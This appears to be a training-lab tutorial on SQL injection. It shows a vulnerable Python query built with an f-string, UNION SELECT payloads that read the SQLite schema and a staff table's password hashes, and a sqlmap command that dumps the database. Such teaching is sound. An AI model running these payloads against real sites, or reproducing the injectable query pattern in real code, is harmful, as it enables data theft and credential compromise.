# SQL injection

## The bug
The app concatenates your input straight into a SQL query:

```python
# vulnerable
db.execute(f"SELECT id, customer FROM invoices WHERE customer LIKE '%{q}%'")
```

Send a `q` containing a single quote and you break out of the string, changing the query's meaning.

## Confirm it
Submit a single quote and look for a database error:

```
http://TARGET/search?q='
```

An error such as *unrecognized token* or *syntax error* confirms the input is not sanitised.

## UNION-based extraction
If the results are shown on the page, `UNION SELECT` lets you append rows from **other tables**.
First match the column count (here: 3 columns — id, customer, amount):

```
' UNION SELECT 1,2,3-- -
```

Then swap in the data you want. On SQLite the schema lives in `sqlite_master`:

```
' UNION SELECT name,sql,3 FROM sqlite_master-- -
' UNION SELECT username,role,password_md5 FROM staff-- -
```

`-- -` comments out the rest of the original query. Now you can read a table the app never meant to expose.

## Automating it
`sqlmap` does the tedious parts once you know the injectable parameter:

```
sqlmap -u 'http://TARGET/search?q=1' --batch --dump
```

Hashes you recover go to the cracking lesson next. **Ledger** is the box for this.
